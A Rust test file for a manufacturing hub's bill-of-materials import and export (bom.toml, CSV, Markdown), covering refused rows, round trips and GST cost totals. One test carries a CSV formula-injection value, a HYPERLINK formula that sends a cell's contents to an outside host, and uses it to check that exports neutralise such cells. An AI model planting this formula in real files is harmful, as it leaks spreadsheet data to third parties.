//! Import and export of a product's bill of materials: cad-to-bom's
//! `bom.toml`, CSV and Markdown. An import reports what it refused and the
//! one value it fills in (a new item's class `part`); an export reads back as
//! the same lines.

#![allow(clippy::unwrap_used, clippy::panic)]

use std::collections::BTreeMap;

use harness_core::exchange::{parse, Format};
use harness_core::product::ProductCommand;
use harness_core::sourcing::SourcingCommand;
use harness_core::{
    ActorId, CatalogueId, Command, Context, Digest, Hub, PartId, ProductId, Role, TenantId,
    ToolResult,
};
use serde_json::{json, Value};

mod common;
use common::*;

fn ctx(tenant: &str, actor: &str) -> Context {
    Context {
        tenant: TenantId::parse(tenant).unwrap(),
        actor: ActorId::parse(actor).unwrap(),
        role: Role::Staff,
        run: None,
    }
}

fn product(hub: &Hub, ctx: &Context, command: ProductCommand) -> ToolResult {
    hub.execute(ctx, Command::Product(command))
}

fn create(hub: &Hub, ctx: &Context, id: &str) {
    ok(product(
        hub,
        ctx,
        ProductCommand::Create {
            product: ProductId::parse(id).unwrap(),
            name: format!("Product {id}"),
        },
    ));
}

fn import(hub: &Hub, ctx: &Context, id: &str, format: Format, text: &str) -> ToolResult {
    product(
        hub,
        ctx,
        ProductCommand::Import {
            change: None,
            product: ProductId::parse(id).unwrap(),
            doc: parse(format, text).unwrap(),
        },
    )
}

fn export(
    hub: &Hub,
    ctx: &Context,
    revision: &Digest,
    format: Format,
    cost_at: Option<u32>,
) -> ToolResult {
    product(
        hub,
        ctx,
        ProductCommand::Export {
            revision: revision.clone(),
            format,
            cost_at,
        },
    )
}

fn revision_of(result: &ToolResult) -> Digest {
    Digest::parse(result.metadata["product_revision"].as_str().unwrap()).unwrap()
}

fn text_of(result: ToolResult) -> String {
    ok(result).metadata["text"].as_str().unwrap().to_owned()
}

const BOM_TOML: &str = r#"
title = "Snow blower"
currency = "CAD"

[[parts]]
section = "drive"
name = "608-2RS bearing"
qty = 2
notes = "one each side"
specs = { bore_mm = 8, od_mm = 22, seal = "2RS" }

[[parts.links]]
market = "amazon.ca"
url = "https://example.com/bearing"
price = 9.99

[[parts]]
section = "drive"
name = "GT2 belt"
qty = "1 m"

[[parts]]
name = "Zip ties"
qty = "~60"

[[printed]]
paths = ["STL/*.stl"]
material = "PETG"
"#;

/// What a product revision's lines say, without designators or hashes of the revision itself.
fn lines(hub: &Hub, ctx: &Context, revision: &Digest) -> Vec<Value> {
    let state = hub.state(&ctx.tenant).unwrap();
    state.products.revisions[revision]
        .lines
        .iter()
        .map(|line| json!({ "item": line.item, "quantity": line.quantity, "route": line.route, "note": line.note }))
        .collect()
}

#[test]
fn a_bom_toml_imports_what_it_can_and_reports_the_rest() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    let result = ok(import(&hub, &me, "blower", Format::BomToml, BOM_TOML));

    assert_eq!(result.metadata["imported"].as_array().unwrap().len(), 2);
    assert_eq!(
        result.metadata["catalogue_items_added"],
        json!(["608-2rs-bearing", "gt2-belt"])
    );
    // Text is never turned into a number.
    assert_eq!(result.metadata["refused"][0]["name"], "Zip ties");
    assert!(result.metadata["refused"][0]["reason"]
        .as_str()
        .unwrap()
        .contains("~60"));
    // A link has no capture, so it is not an offer. A printed part is a file.
    assert_eq!(
        result.metadata["links_not_imported"][0]["url"],
        "https://example.com/bearing"
    );
    assert_eq!(result.metadata["not_imported"].as_array().unwrap().len(), 1);
    assert_eq!(result.findings.len(), 3);

    let revision = revision_of(&result);
    assert_eq!(
        lines(&hub, &me, &revision),
        vec![
            json!({ "item": { "catalogue": "608-2rs-bearing" }, "quantity": { "value": "2", "unit": "each" }, "route": "buy", "note": "one each side" }),
            json!({ "item": { "catalogue": "gt2-belt" }, "quantity": { "value": "1000", "unit": "mm" }, "route": "buy", "note": null }),
        ]
    );
    let state = hub.state(&me.tenant).unwrap();
    let bearing =
        &state.products.sourcing.catalogue[&CatalogueId::parse("608-2rs-bearing").unwrap()].content;
    assert_eq!(bearing.class, "drive");
    assert_eq!(
        serde_json::to_value(&bearing.attributes).unwrap(),
        json!({ "bore": { "value": "8", "unit": "mm" }, "od": { "value": "22", "unit": "mm" }, "seal": { "text": "2RS" } })
    );
    assert!(state.products.sourcing.offers.is_empty());

    // The same file again adds nothing, and says why.
    let seq = state.seq;
    let again = import(&hub, &me, "blower", Format::BomToml, BOM_TOML);
    assert!(!again.ok);
    assert!(
        again.summary.contains("already line B001"),
        "{}",
        again.summary
    );
    assert_eq!(hub.state(&me.tenant).unwrap().seq, seq);

    // An item with no attributes gives code nothing to compare: any offer for it waits for a person.
    ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::DeclarePolicy {
            content: serde_json::from_value(json!({ "offer_validity_days": 30, "gst_basis_points": 1500, "approvers": ["priya"] })).unwrap(),
        }),
    ));
    let offer = ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::RecordOffer {
            spec: serde_json::from_value(json!({
                "item": { "catalogue": "gt2-belt" }, "supplier": "belt-co", "url": "https://example.com/belt",
                "price": { "minor_units": 1150, "currency": "NZD", "gst": "included" },
                "pack": { "value": 1000, "unit": "mm" }
            }))
            .unwrap(),
            capture: b"<html>belt</html>".to_vec(),
            capture_media_type: "text/html".into(),
        }),
    ));
    assert_eq!(offer.metadata["standing"], "alternate_needs_approval");
}

#[test]
fn an_export_reads_back_as_the_same_lines() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    // A made part beside the bought items.
    let part = PartId::parse("bracket").unwrap();
    ok(hub.execute(
        &me,
        Command::CreatePart {
            part: part.clone(),
            name: "Bracket, \"left\"".into(),
        },
    ));
    let geometry = ok(hub.execute(
        &me,
        Command::AddArtifact {
            bytes: b"step".to_vec(),
            media_type: "model/step".into(),
            name: None,
        },
    ))
    .artifacts[0]
        .clone();
    let bracket = ok(hub.execute(
        &me,
        Command::CreateRevision {
            part,
            parent: None,
            artifacts: BTreeMap::from([("geometry".to_owned(), geometry)]),
            material: None,
            quantity: None,
            units: BTreeMap::new(),
        },
    ))
    .metadata["revision"]
        .as_str()
        .unwrap()
        .to_owned();
    create(&hub, &me, "blower");
    let first = revision_of(&ok(import(&hub, &me, "blower", Format::BomToml, BOM_TOML)));
    let with_part = format!("Designator,Kind,Reference,Name,Quantity,Unit,Route\nA1,part_revision,{bracket},Bracket,2,each,make\n");
    let original = revision_of(&ok(import(&hub, &me, "blower", Format::Csv, &with_part)));
    assert_eq!(
        hub.state(&me.tenant).unwrap().products.revisions[&original].parent,
        Some(first)
    );
    let wanted = lines(&hub, &me, &original);
    assert_eq!(wanted.len(), 3);

    // CSV and Markdown carry every line by kind and reference, into the same tenant.
    for (format, name) in [
        (Format::Csv, "from-csv"),
        (Format::Markdown, "from-markdown"),
    ] {
        let text = text_of(export(&hub, &me, &original, format, None));
        assert!(text.contains("Designator"));
        assert!(text.contains(&bracket));
        create(&hub, &me, name);
        let back = ok(import(&hub, &me, name, format, &text));
        assert!(
            back.metadata["refused"].as_array().unwrap().is_empty(),
            "{back:#?}"
        );
        assert_eq!(back.metadata["catalogue_items_added"], json!([]));
        assert_eq!(lines(&hub, &me, &revision_of(&back)), wanted, "{format:?}");
        let state = hub.state(&me.tenant).unwrap();
        let designators: Vec<_> = state.products.revisions[&revision_of(&back)]
            .lines
            .iter()
            .map(|l| l.designator.to_string())
            .collect();
        assert_eq!(designators, ["A1", "B001", "B002"]);
    }

    // bom.toml carries the bought items with their specifications, into a tenant that has none of them.
    let toml = text_of(export(&hub, &me, &original, Format::BomToml, None));
    assert!(toml.contains("# A1 part_revision"), "{toml}");
    let them = ctx("other", "sam");
    create(&hub, &them, "copy");
    let copied = ok(import(&hub, &them, "copy", Format::BomToml, &toml));
    assert!(
        copied.metadata["refused"].as_array().unwrap().is_empty(),
        "{copied:#?}"
    );
    let bought: Vec<_> = wanted
        .iter()
        .filter(|line| line["route"] == "buy")
        .cloned()
        .collect();
    assert_eq!(lines(&hub, &them, &revision_of(&copied)), bought);
    let ours = hub.state(&me.tenant).unwrap().products.sourcing.catalogue;
    let theirs = hub.state(&them.tenant).unwrap().products.sourcing.catalogue;
    assert_eq!(theirs, ours);
}

#[test]
fn a_cost_export_shows_dollars_and_says_when_it_is_incomplete() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    let revision = revision_of(&ok(import(
        &hub,
        &me,
        "blower",
        Format::Markdown,
        "| Qty | Part | Notes |\n|---|---|---|\n| 4 | M5 screw | zinc |\n| 1 | Motor | |\n",
    )));
    ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::DeclarePolicy {
            content: serde_json::from_value(json!({ "offer_validity_days": 30, "gst_basis_points": 1500, "approvers": ["priya"] })).unwrap(),
        }),
    ));
    let offer = ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::RecordOffer {
            spec: serde_json::from_value(json!({
                "item": { "catalogue": "m5-screw" }, "supplier": "fastener-co", "url": "https://example.com/m5",
                "price": { "minor_units": 1150, "currency": "NZD", "gst": "included" },
                "pack": { "value": 50, "unit": "each" }
            }))
            .unwrap(),
            capture: b"<html>50 for $11.50</html>".to_vec(),
            capture_media_type: "text/html".into(),
        }),
    ));
    let offer = Digest::parse(offer.metadata["offer"].as_str().unwrap()).unwrap();
    ok(product(
        &hub,
        &ctx("lightspeed", "priya"),
        ProductCommand::Sourcing(SourcingCommand::ApproveAlternate { offer }),
    ));

    let csv = text_of(export(&hub, &me, &revision, Format::Csv, Some(1)));
    let rows: Vec<&str> = csv.lines().collect();
    assert!(rows[0].starts_with(
        "Name,Kind,Reference,Route,Need,Unit,Basis,To buy ex GST (NZD),To buy GST,To buy incl GST,"
    ));
    let screw = rows
        .iter()
        .find(|row| row.starts_with("M5 screw,"))
        .unwrap();
    // One pack: $10.00 + $1.50 GST = $11.50. Four of fifty used: $0.80 + $0.12 = $0.92.
    assert!(
        screw.contains(",offered,10.00,1.50,11.50,0.80,0.12,0.92,fastener-co,no,"),
        "{screw}"
    );
    let motor = rows.iter().find(|row| row.starts_with("Motor,")).unwrap();
    assert!(
        motor.contains(",none,,,,,,,,no,no offer is recorded"),
        "{motor}"
    );
    let total = rows.last().unwrap();
    assert!(total.starts_with("Priced total (INCOMPLETE),"), "{total}");
    assert!(
        total.contains(",10.00,1.50,11.50,0.80,0.12,0.92,"),
        "{total}"
    );
    assert!(
        total.ends_with("\"1 unpriced, 0 estimated, 0 stale\""),
        "{total}"
    );

    let markdown = text_of(export(&hub, &me, &revision, Format::Markdown, Some(1)));
    assert!(markdown.starts_with("| Name | Kind |"));
    assert!(markdown.contains("| Priced total (INCOMPLETE) |"));

    let refused = export(&hub, &me, &revision, Format::BomToml, Some(1));
    assert!(!refused.ok && refused.summary.contains("not a cost"));
    assert!(!export(&hub, &me, &Digest::of(b"missing"), Format::Csv, None).ok);
}

#[test]
fn rows_that_cannot_be_trusted_are_refused_one_by_one() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    ok(import(
        &hub,
        &me,
        "blower",
        Format::Csv,
        "Name,Qty,Class\nM5 screw,4,screw\n",
    ));
    let before = hub.state(&me.tenant).unwrap();

    let unknown = Digest::of(b"never stored");
    let csv = format!(
        "Designator,Kind,Reference,Name,Quantity,Unit,Route,Class\n\
         ,,,Washer,10,,,\n\
         ,,,M5 screw,2,,,bolt\n\
         ,part_revision,{unknown},Ghost,1,each,make,\n\
         ,part_revision,not-a-hash,Ghost,1,each,make,\n\
         ,widget,abc,Thing,1,each,,\n\
         B001,,,Spring,1,each,,\n\
         ,,,Tube,1.5,,,\n\
         ,,,Cable,2,furlongs,,\n\
         ,,,Nut,3,each,sideways,\n\
         ,,,,5,each,,\n"
    );
    let result = ok(import(&hub, &me, "blower", Format::Csv, &csv));
    assert_eq!(result.metadata["imported"].as_array().unwrap().len(), 1);
    assert_eq!(result.metadata["catalogue_items_added"], json!(["washer"]));
    let reasons: Vec<&str> = result.metadata["refused"]
        .as_array()
        .unwrap()
        .iter()
        .map(|entry| entry["reason"].as_str().unwrap())
        .collect();
    for (reason, needle) in reasons.iter().zip([
        "different specification",
        "was not found",
        "not a hash",
        "not known",
        "already used",
        "fraction of an item",
        "not a number with a unit",
        "not make, buy or buy_custom",
        "no name",
    ]) {
        assert!(
            reason.contains(needle),
            "{reason:?} does not mention {needle:?}"
        );
    }
    assert_eq!(reasons.len(), 9);
    let after = hub.state(&me.tenant).unwrap();
    assert_eq!(
        after.products.sourcing.catalogue.len(),
        before.products.sourcing.catalogue.len() + 1
    );
    assert_eq!(
        after.seq,
        before.seq + 2,
        "one catalogue item and one product revision"
    );

    // A file with nothing usable writes nothing.
    for text in ["Name,Qty\nZip ties,~60\n", "Name,Qty\n"] {
        let refused = import(&hub, &me, "blower", Format::Csv, text);
        assert!(
            !refused.ok && refused.recovery_hint.is_some(),
            "{refused:#?}"
        );
    }
    assert!(!import(&hub, &me, "missing", Format::Csv, "Name,Qty\nNut,1\n").ok);
    assert_eq!(hub.state(&me.tenant).unwrap(), after);
    assert_eq!(hub.verify(&me.tenant).unwrap(), after);
}

/// A catalogue item whose id holds `_`, made to a standard, with units the
/// bom.toml suffixes do not cover, on one line of product `held` with `note`.
fn odd_item_product(hub: &Hub, me: &Context, note: &str) -> Digest {
    ok(product(
        hub,
        me,
        ProductCommand::Sourcing(SourcingCommand::AddCatalogueItem {
            item: CatalogueId::parse("m3_screw").unwrap(),
            content: serde_json::from_value(json!({
                "name": "-M3 screw", "class": "screw", "standard": "ISO 4762",
                "attributes": {
                    "thread": { "text": "M3" },
                    "torque": { "value": "1.2", "unit": "N·m" },
                    "length": { "value": 16, "unit": "MM" },
                    "head": { "value": "5.5", "unit": "mm" }
                }
            }))
            .unwrap(),
        }),
    ));
    create(hub, me, "held");
    let revised = ok(product(
        hub,
        me,
        ProductCommand::Revise {
            product: ProductId::parse("held").unwrap(),
            parent: None,
            lines: vec![serde_json::from_value(json!({
                "designator": "A1", "item": { "catalogue": "m3_screw" },
                "quantity": { "value": "4", "unit": "each" }, "route": "buy", "note": note
            }))
            .unwrap()],
            change: None,
        },
    ));
    revision_of(&revised)
}

#[test]
fn an_export_keeps_a_catalogue_id_as_written() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    let original = odd_item_product(&hub, &me, "zinc");
    let wanted = lines(&hub, &me, &original);
    for (format, name) in [
        (Format::Csv, "from-csv"),
        (Format::Markdown, "from-markdown"),
        (Format::BomToml, "from-toml"),
    ] {
        let text = text_of(export(&hub, &me, &original, format, None));
        create(&hub, &me, name);
        let back = ok(import(&hub, &me, name, format, &text));
        assert!(
            back.metadata["refused"].as_array().unwrap().is_empty(),
            "{format:?}: {back:#?}"
        );
        assert_eq!(
            back.metadata["catalogue_items_added"],
            json!([]),
            "{format:?}"
        );
        assert_eq!(back.metadata["catalogue_items_reused"], json!(["m3_screw"]));
        assert_eq!(lines(&hub, &me, &revision_of(&back)), wanted, "{format:?}");
    }
    // Into a tenant that has none of it, bom.toml carries the standard and
    // every unit as written.
    let toml = text_of(export(&hub, &me, &original, Format::BomToml, None));
    let them = ctx("other", "sam");
    create(&hub, &them, "copy");
    let copied = ok(import(&hub, &them, "copy", Format::BomToml, &toml));
    assert_eq!(
        copied.metadata["catalogue_items_added"],
        json!(["m3_screw"])
    );
    assert_eq!(copied.metadata["not_imported"], json!([]), "{toml}");
    let ours = hub.state(&me.tenant).unwrap().products.sourcing.catalogue;
    let theirs = hub.state(&them.tenant).unwrap().products.sourcing.catalogue;
    assert_eq!(theirs, ours, "{toml}");
}

/// A measure `bore` in mm would be written `bore_mm`, the key of a separate
/// text attribute: the export writes the measure in its long form instead, and
/// another tenant reads back the same two attributes.
#[test]
fn a_bom_toml_export_never_writes_one_spec_key_twice() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::AddCatalogueItem {
            item: CatalogueId::parse("bearing").unwrap(),
            content: serde_json::from_value(json!({
                "name": "Bearing", "class": "bearing",
                "attributes": {
                    "bore": { "value": 8, "unit": "mm" },
                    "bore_mm": { "text": "H7 fit" },
                    "od": { "value": 22, "unit": "mm" }
                }
            }))
            .unwrap(),
        }),
    ));
    create(&hub, &me, "held");
    let revision = revision_of(&ok(product(
        &hub,
        &me,
        ProductCommand::Revise {
            product: ProductId::parse("held").unwrap(),
            parent: None,
            lines: vec![serde_json::from_value(json!({
                "designator": "A1", "item": { "catalogue": "bearing" },
                "quantity": { "value": "1", "unit": "each" }, "route": "buy"
            }))
            .unwrap()],
            change: None,
        },
    )));
    let toml = text_of(export(&hub, &me, &revision, Format::BomToml, None));
    assert!(toml.parse::<toml::Table>().is_ok(), "{toml}");
    let them = ctx("other", "sam");
    create(&hub, &them, "copy");
    let copied = ok(import(&hub, &them, "copy", Format::BomToml, &toml));
    assert_eq!(copied.metadata["not_imported"], json!([]), "{toml}");
    let ours = hub.state(&me.tenant).unwrap().products.sourcing.catalogue;
    let theirs = hub.state(&them.tenant).unwrap().products.sourcing.catalogue;
    assert_eq!(theirs, ours, "{toml}");
}

#[test]
fn a_file_saved_with_a_byte_order_mark_reads_its_first_column() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    for (format, text, name) in [
        (
            Format::Csv,
            "\u{feff}Designator,Name,Qty\nA7,Washer,2\n",
            "csv",
        ),
        (
            Format::Markdown,
            "\u{feff}| Designator | Name | Qty |\n|---|---|---|\n| A7 | Washer | 2 |\n",
            "markdown",
        ),
    ] {
        create(&hub, &me, name);
        let result = ok(import(&hub, &me, name, format, text));
        assert_eq!(
            result.metadata["imported"][0]["designator"], "A7",
            "{format:?}"
        );
    }
}

#[test]
fn a_csv_export_never_starts_a_cell_with_a_formula_and_reads_back_the_same() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    let note = "=HYPERLINK(\"http://x/?\"&A1,\"fastener-co\")";
    let original = odd_item_product(&hub, &me, note);
    let text = text_of(export(&hub, &me, &original, Format::Csv, None));
    // Every cell that would start with = + - or @ is written after a quote mark.
    for row in text.lines().skip(1) {
        for cell in row.split(',') {
            let cell = cell.trim_start_matches('"');
            assert!(
                !cell.starts_with(['=', '+', '-', '@']),
                "{cell:?} in {text}"
            );
        }
    }
    assert!(text.contains(",'-M3 screw,"), "{text}");
    create(&hub, &me, "back");
    let back = ok(import(&hub, &me, "back", Format::Csv, &text));
    assert_eq!(
        lines(&hub, &me, &revision_of(&back)),
        lines(&hub, &me, &original)
    );
}

#[test]
fn every_markdown_table_with_the_same_columns_is_read_and_the_rest_is_reported() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    let text = "# Parts\n\n| Note | Qty | Part |\n|---|---|---|\n| zinc | 4 | Screw |\n|| 2 | Washer |\n\n\
                ## Electrical\n\n| note | qty | part |\n|---|---|---|\n| | 1 | Motor |\n\n\
                ## Tools\n\n| Tool | Count |\n|---|---|\n| Hex key | 1 |\n";
    let result = ok(import(&hub, &me, "blower", Format::Markdown, text));
    assert_eq!(
        result.metadata["catalogue_items_added"],
        json!(["motor", "screw", "washer"])
    );
    let washer = result.metadata["imported"]
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["item"]["catalogue"] == "washer")
        .unwrap();
    assert_eq!(washer["quantity"]["value"], "2");
    let not_imported = result.metadata["not_imported"].as_array().unwrap();
    assert_eq!(not_imported.len(), 1, "{not_imported:?}");
    assert!(
        not_imported[0].as_str().unwrap().contains("2 line(s)"),
        "{not_imported:?}"
    );
}

fn refused_reasons(result: &ToolResult) -> Vec<String> {
    result.metadata["refused"]
        .as_array()
        .unwrap()
        .iter()
        .map(|entry| entry["reason"].as_str().unwrap().to_owned())
        .collect()
}

#[test]
fn a_row_the_revision_would_refuse_is_refused_alone() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    let blower = revision_of(&ok(import(
        &hub,
        &me,
        "blower",
        Format::Csv,
        "Name,Qty\nM5 screw,4\n",
    )));
    create(&hub, &me, "frame");
    let long = "x".repeat(300);
    let csv = format!(
        "Kind,Reference,Name,Quantity,Unit,Route,Note\n\
         ,,Washer,2,,,\n\
         ,,Spare,0,,,\n\
         ,,Gasket,1,,,{long}\n\
         product_revision,{blower},Blower,500,mm,make,\n\
         ,,{long},1,,,\n"
    );
    let result = ok(import(&hub, &me, "frame", Format::Csv, &csv));
    assert_eq!(result.metadata["imported"].as_array().unwrap().len(), 1);
    assert_eq!(result.metadata["catalogue_items_added"], json!(["washer"]));
    let reasons = refused_reasons(&result);
    assert_eq!(reasons.len(), 4, "{reasons:?}");
    for (reason, needle) in reasons.iter().zip([
        "is zero",
        "maximum length",
        "counted with unit each",
        "maximum length",
    ]) {
        assert!(
            reason.contains(needle),
            "{reason:?} does not mention {needle:?}"
        );
    }

    // A product cannot contain itself.
    let own =
        format!("Kind,Reference,Name,Quantity\n,,Nut,1\nproduct_revision,{blower},Blower,1\n");
    let result = ok(import(&hub, &me, "blower", Format::Csv, &own));
    assert_eq!(result.metadata["imported"].as_array().unwrap().len(), 1);
    assert!(
        refused_reasons(&result)[0].contains("contain itself"),
        "{result:#?}"
    );
    hub.verify(&me.tenant).unwrap();
}

#[test]
fn an_import_reports_the_class_it_fills_in_and_reuses_only_accepted_rows() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    ok(import(
        &hub,
        &me,
        "blower",
        Format::Csv,
        "Name,Qty,Class\nM5 screw,4,screw\n",
    ));
    create(&hub, &me, "frame");
    let result = ok(import(
        &hub,
        &me,
        "frame",
        Format::Csv,
        "Name,Qty,Route\nM5 screw,2,sideways\nWasher,10,\nSpring,1,\n",
    ));
    // The screw row was refused, so nothing was reused.
    assert_eq!(result.metadata["catalogue_items_reused"], json!([]));
    assert_eq!(
        result.metadata["catalogue_items_added"],
        json!(["spring", "washer"])
    );
    assert_eq!(
        result.metadata["catalogue_items_given_class_part"],
        json!(["spring", "washer"])
    );
    assert!(
        result
            .findings
            .iter()
            .any(|finding| finding.contains("given the class \"part\"")),
        "{:#?}",
        result.findings
    );
}

#[test]
fn a_bom_toml_export_writes_no_price_it_cannot_read_as_hundredths() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "blower");
    let revision = revision_of(&ok(import(&hub, &me, "blower", Format::BomToml, BOM_TOML)));
    ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::DeclarePolicy {
            content: serde_json::from_value(json!({ "offer_validity_days": 30, "gst_basis_points": 1500, "approvers": ["priya"] })).unwrap(),
        }),
    ));
    for (supplier, minor_units, currency) in [("yen-co", 1500, "JPY"), ("kiwi-co", 999, "NZD")] {
        let offer = ok(product(
            &hub,
            &me,
            ProductCommand::Sourcing(SourcingCommand::RecordOffer {
                spec: serde_json::from_value(json!({
                    "item": { "catalogue": "608-2rs-bearing" }, "supplier": supplier,
                    "url": format!("https://example.com/{supplier}"),
                    "price": { "minor_units": minor_units, "currency": currency, "gst": "included" },
                    "pack": { "value": 1, "unit": "each" },
                    "attributes": { "bore": { "value": 8, "unit": "mm" }, "od": { "value": 22, "unit": "mm" }, "seal": { "text": "2RS" } }
                }))
                .unwrap(),
                capture: supplier.as_bytes().to_vec(),
                capture_media_type: "text/html".into(),
            }),
        ));
        assert_eq!(offer.metadata["standing"], "match");
    }
    let toml = text_of(export(&hub, &me, &revision, Format::BomToml, None));
    assert!(toml.contains("https://example.com/yen-co"), "{toml}");
    assert!(toml.contains("price = 9.99\ncurrency = \"NZD\""), "{toml}");
    assert!(!toml.contains("JPY"), "{toml}");
    assert_eq!(toml.matches("price = ").count(), 1, "{toml}");
}

#[test]
fn a_refused_row_does_not_mark_its_item_as_given_the_class_part() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "frame");
    // The first bolt row has no class and is refused; the second states one.
    let result = ok(import(
        &hub,
        &me,
        "frame",
        Format::Csv,
        "Name,Qty,Route,Class\nBolt,2,sideways,\nBolt,4,,screw\n",
    ));
    assert_eq!(result.metadata["catalogue_items_added"], json!(["bolt"]));
    assert_eq!(
        result.metadata["catalogue_items_given_class_part"],
        json!([]),
        "{result:#?}"
    );
}

#[test]
fn one_item_on_two_lines_imports_and_reads_back_as_two_lines() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "frame");
    // A third-party list naming the same screw in two sections.
    let file = "Designator,Name,Quantity,Unit\nF1,M5 screw,4,each\nF2,M5 screw,2,each\n";
    let first = ok(import(&hub, &me, "frame", Format::Csv, file));
    assert!(
        first.metadata["refused"].as_array().unwrap().is_empty(),
        "{first:#?}"
    );
    assert_eq!(first.metadata["catalogue_items_added"], json!(["m5-screw"]));
    let original = revision_of(&first);
    let wanted = lines(&hub, &me, &original);
    assert_eq!(wanted.len(), 2);
    for (format, name) in [
        (Format::Csv, "from-csv"),
        (Format::Markdown, "from-markdown"),
    ] {
        let text = text_of(export(&hub, &me, &original, format, None));
        create(&hub, &me, name);
        let back = ok(import(&hub, &me, name, format, &text));
        assert!(
            back.metadata["refused"].as_array().unwrap().is_empty(),
            "{format:?}: {back:#?}"
        );
        assert_eq!(lines(&hub, &me, &revision_of(&back)), wanted, "{format:?}");
    }
    let toml = text_of(export(&hub, &me, &original, Format::BomToml, None));
    let them = ctx("other", "sam");
    create(&hub, &them, "copy");
    let copied = ok(import(&hub, &them, "copy", Format::BomToml, &toml));
    assert!(
        copied.metadata["refused"].as_array().unwrap().is_empty(),
        "{copied:#?}"
    );
    assert_eq!(lines(&hub, &them, &revision_of(&copied)), wanted);
}

#[test]
fn a_description_column_names_the_item_and_unknown_columns_are_reported() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    create(&hub, &me, "frame");
    let file = "Item,Qty,Description,Supplier\n1,4,M5 screw,fastener-co\n";
    let result = ok(import(&hub, &me, "frame", Format::Csv, file));
    assert_eq!(
        result.metadata["catalogue_items_added"],
        json!(["m5-screw"])
    );
    let not_imported = result.metadata["not_imported"].to_string();
    assert!(not_imported.contains("Item"), "{not_imported}");
    assert!(not_imported.contains("Supplier"), "{not_imported}");
}

#[test]
fn a_long_measure_reads_back_exactly_through_bom_toml() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::AddCatalogueItem {
            item: CatalogueId::parse("rail").unwrap(),
            content: serde_json::from_value(json!({
                "name": "Rail", "class": "rail",
                "attributes": {
                    "length": { "value": "12345678901.123456", "unit": "mm" },
                    "width": { "value": "20", "unit": "mm" }
                }
            }))
            .unwrap(),
        }),
    ));
    create(&hub, &me, "frame");
    let original = revision_of(&ok(import(
        &hub,
        &me,
        "frame",
        Format::Csv,
        "Name,Id,Quantity\nRail,rail,1\n",
    )));
    let toml = text_of(export(&hub, &me, &original, Format::BomToml, None));
    let them = ctx("other", "sam");
    create(&hub, &them, "copy");
    let copied = ok(import(&hub, &them, "copy", Format::BomToml, &toml));
    assert!(
        copied.metadata["refused"].as_array().unwrap().is_empty(),
        "{copied:#?}"
    );
    let ours = hub.state(&me.tenant).unwrap().products.sourcing.catalogue;
    let theirs = hub.state(&them.tenant).unwrap().products.sourcing.catalogue;
    assert_eq!(theirs, ours, "{toml}");
}

#[test]
fn a_row_with_a_class_reuses_an_item_with_attributes_of_that_name_and_class() {
    let dir = tempfile::tempdir().unwrap();
    let hub = hub(dir.path());
    let me = ctx("lightspeed", "mario");
    ok(product(
        &hub,
        &me,
        ProductCommand::Sourcing(SourcingCommand::AddCatalogueItem {
            item: CatalogueId::parse("m5-screw").unwrap(),
            content: serde_json::from_value(json!({
                "name": "M5 screw", "class": "screw",
                "attributes": { "thread": { "text": "M5" } }
            }))
            .unwrap(),
        }),
    ));
    create(&hub, &me, "frame");
    let reused = ok(import(
        &hub,
        &me,
        "frame",
        Format::Csv,
        "Name,Qty,Class\nM5 screw,4,screw\n",
    ));
    assert!(
        reused.metadata["refused"].as_array().unwrap().is_empty(),
        "{reused:#?}"
    );
    assert_eq!(reused.metadata["catalogue_items_added"], json!([]));
    // Another class is another item.
    create(&hub, &me, "other");
    let refused = import(
        &hub,
        &me,
        "other",
        Format::Csv,
        "Name,Qty,Class\nM5 screw,4,bolt\n",
    );
    assert!(!refused.ok, "{refused:#?}");
}
